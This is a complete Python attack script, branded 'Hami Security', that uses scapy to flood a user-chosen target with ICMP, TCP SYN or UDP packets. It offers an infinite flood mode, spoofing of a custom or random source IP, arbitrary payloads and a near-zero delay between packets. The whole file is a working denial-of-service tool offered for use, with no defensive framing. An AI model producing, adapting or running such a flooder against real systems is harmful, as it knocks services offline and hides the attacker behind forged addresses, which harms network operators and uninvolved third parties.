#!/usr/bin/env python3
import os
import sys
import socket
import threading
import time
import binascii
from scapy.all import IP, ICMP, TCP, UDP, send, RandIP
from colorama import init, Fore, Style

init(autoreset=True)
BANNER = """
██╗  ██╗ █████╗ ███╗   ███╗██╗    ███████╗███████╗ ██████╗██╗   ██╗██████╗ ██╗████████╗██╗   ██╗
██║  ██║██╔══██╗████╗ ████║██║    ██╔════╝██╔════╝██╔════╝██║   ██║██╔══██╗██║╚══██╔══╝╚██╗ ██╔╝
███████║███████║██╔████╔██║██║    ███████╗█████╗  ██║     ██║   ██║██████╔╝██║   ██║    ╚████╔╝ 
██╔══██║██╔══██║██║╚██╔╝██║██║    ╚════██║██╔══╝  ██║     ██║   ██║██╔══██╗██║   ██║     ╚██╔╝  
██║  ██║██║  ██║██║ ╚═╝ ██║██║    ███████║███████╗╚██████╗╚██████╔╝██║  ██║██║   ██║      ██║   
╚═╝  ╚═╝╚═╝  ╚═╝╚═╝     ╚═╝╚═╝    ╚══════╝╚══════╝ ╚═════╝ ╚═════╝ ╚═╝  ╚═╝╚═╝   ╚═╝      ╚═╝   
"""
HAMI_SECURITY = """
██╗  ██╗ █████╗ ███╗   ███╗██╗    ███████╗███████╗ ██████╗██╗   ██╗██████╗ ██╗████████╗██╗   ██╗
██║  ██║██╔══██╗████╗ ████║██║    ██╔════╝██╔════╝██╔════╝██║   ██║██╔══██╗██║╚══██╔══╝╚██╗ ██╔╝
███████║███████║██╔████╔██║██║    ███████╗█████╗  ██║     ██║   ██║██████╔╝██║   ██║    ╚████╔╝ 
██╔══██║██╔══██║██║╚██╔╝██║██║    ╚════██║██╔══╝  ██║     ██║   ██║██╔══██╗██║   ██║     ╚██╔╝  
██║  ██║██║  ██║██║ ╚═╝ ██║██║    ███████║███████╗╚██████╗╚██████╔╝██║  ██║██║   ██║      ██║   
╚═╝  ╚═╝╚═╝  ╚═╝╚═╝     ╚═╝╚═╝    ╚══════╝╚══════╝ ╚═════╝ ╚═════╝ ╚═╝  ╚═╝╚═╝   ╚═╝      ╚═╝   
"""
GREEN = Fore.GREEN
CYAN = Fore.CYAN
YELLOW = Fore.YELLOW
RED = Fore.RED
RESET = Style.RESET_ALL
BOLD = Style.BRIGHT
stop_sending = threading.Event()
def print_banner():
    os.system('cls' if os.name == 'nt' else 'clear')
    print(f"{GREEN}{BANNER}")
    print(f"{CYAN}{HAMI_SECURITY}")
    print(f"{YELLOW}{'='*100}")
    print(f"{BOLD}{GREEN}Hami Security - Advanced Packet Sender[FLOOD & SPOOF CONTROL]")
    print(f"{YELLOW}{'='*100}{RESET}\n")
def resolve_host(host):
    try:
        return socket.gethostbyname(host.strip())
    except:
        print(f"{RED}[!] Invalid target: {host}")
        return None
def validate_port(port_str):
    try:
        p = int(port_str)
        if 1 <= p <= 65535:
            return p
        else:
            print(f"{RED}[!] Port must be between 1 and 65535")
            return None
    except:
        print(f"{RED}[!] Invalid port: {port_str}")
        return None
def validate_ip(ip):
    try:
        socket.inet_aton(ip)
        return ip
    except:
        print(f"{RED}[!] Invalid source IP: {ip}")
        return None
def get_local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        print(f"{RED}[!] Could not determine local IP. Using random IP.")
        return None
def get_payload_input():
    print(f"{CYAN}[?] Enter payload (text or 0xhex): ", end="")
    payload = input().strip()
    if not payload:
        return b""
    try:
        if payload.startswith("0x"):
            return binascii.unhexlify(payload[2:].replace(" ", ""))
        else:
            return payload.encode('utf-8')
    except Exception as e:
        print(f"{RED}[!] Invalid payload: {e}")
        return None
def send_packets(target_ip, packet_type, count, port, src_ip, payload, delay):
    global stop_sending
    sent = 0
    is_flood = count == 0
    print(f"{GREEN}[*] Initializing packet storm...{RESET}")
    if is_flood:
        print(f"{YELLOW}[*] FLOOD MODE ACTIVATED: Infinite packets until stopped!")
    print(f"{YELLOW}[*] Target: {target_ip} | Type: {packet_type} | Count: {'∞' if is_flood else count} | Port: {port or 'N/A'} | Spoof: {src_ip or 'Local IP'}{RESET}\n")

    try:
        while not stop_sending.is_set():
            if not is_flood and sent >= count:
                break
            ip_layer = IP(dst=target_ip)
            if src_ip:
                ip_layer.src = src_ip
            else:
                ip_layer.src = get_local_ip() or RandIP() 
            if packet_type == "ICMP":
                packet = ip_layer / ICMP() / payload
            elif packet_type == "TCP":
                packet = ip_layer / TCP(dport=port, sport=12345 + (sent % 10000), flags="S") / payload
            elif packet_type == "UDP":
                packet = ip_layer / UDP(dport=port, sport=12345 + (sent % 10000)) / payload
            send(packet, verbose=0)
            sent += 1
            count_display = "∞" if is_flood else f"{sent}/{count}"
            print(f"{GREEN}>>> [{count_display}] {packet_type} → {target_ip}:{port or ''} [SRC: {ip_layer.src}]", end="\r")
            time.sleep(delay)
        if not stop_sending.is_set() and not is_flood:
            print(f"\n\n{GREEN}[+] PACKET STORM COMPLETED: {sent} packets sent!")
        else:
            print(f"\n\n{YELLOW}[!] FLOOD STOPPED: {sent} packets sent in total.")
    except Exception as e:
        print(f"\n{RED}[!] ERROR: {e}")
    finally:
        print(f"{YELLOW}[*] Operation finished.{RESET}")
def signal_handler(sig, frame):
    global stop_sending
    print(f"\n{RED}[!] Ctrl+C detected. Stopping flood...{RESET}")
    stop_sending.set()
    time.sleep(0.5)
    print(f"{YELLOW}[*] Flood terminated gracefully.{RESET}")
    sys.exit(0)
def main():
    import signal
    signal.signal(signal.SIGINT, signal_handler)
    print_banner()
    target = input(f"{CYAN}[?] Target (IP/URL): {RESET}").strip()
    if not target:
        print(f"{RED}[!] Target is required!")
        return
    target_ip = resolve_host(target)
    if not target_ip:
        return   
    print(f"{CYAN}[?] Select packet type:")
    print(f"    1. ICMP")
    print(f"    2. TCP")
    print(f"    3. UDP")
    choice = input(f"{CYAN}[?] Choice (1-3): {RESET}").strip()
    types = {"1": "ICMP", "2": "TCP", "3": "UDP"}
    packet_type = types.get(choice)
    if not packet_type:
        print(f"{RED}[!] Invalid choice!")
        return
    port = None
    if packet_type in ["TCP", "UDP"]:
        port_str = input(f"{CYAN}[?] Destination Port (1-65535): {RESET}").strip()
        port = validate_port(port_str)
        if not port:
            return
    count_input = input(f"{CYAN}[?] Number of packets (0 or 'inf' for infinite flood): {RESET}").strip().lower()
    if count_input in ['0', 'inf', 'infinite', 'flood']:
        count = 0  
    else:
        try:
            count = int(count_input)
            if count <= 0:
                print(f"{RED}[!] Count must be positive or 0 for flood!")
                return
        except:
            print(f"{RED}[!] Invalid count!")
            return
    spoof_choice = input(f"{CYAN}[?] Do you want to spoof source IP? (y/n): {RESET}").strip().lower()
    src_ip = None
    if spoof_choice == 'y':
        spoof = input(f"{CYAN}[?] Spoof source IP (leave empty for random): {RESET}").strip()
        src_ip = validate_ip(spoof) if spoof else None
    else:
        print(f"{YELLOW}[*] Using local IP address for source.")   
    payload = get_payload_input()
    if payload is None:
        return
    delay_str = input(f"{CYAN}[?] Delay between packets (seconds, default 0.01): {RESET}").strip()
    try:
        delay = float(delay_str) if delay_str else 0.01
        if delay < 0:
            raise ValueError
    except:
        print(f"{RED}[!] Invalid delay!")
        return 
    print(f"\n{YELLOW}[!] Ready to launch packet storm!")
    if count == 0:
        print(f"{RED}[!] FLOOD MODE: This will continue until you press Ctrl+C!")
    confirm = input(f"{CYAN}[?] Press Enter to start, or Ctrl+C to cancel...{RESET}")    
    send_packets(target_ip, packet_type, count, port, src_ip, payload, delay)
if __name__ == "__main__":
    try:
        main()
    except Exception as e:
        print(f"{RED}[!] FATAL ERROR: {e}")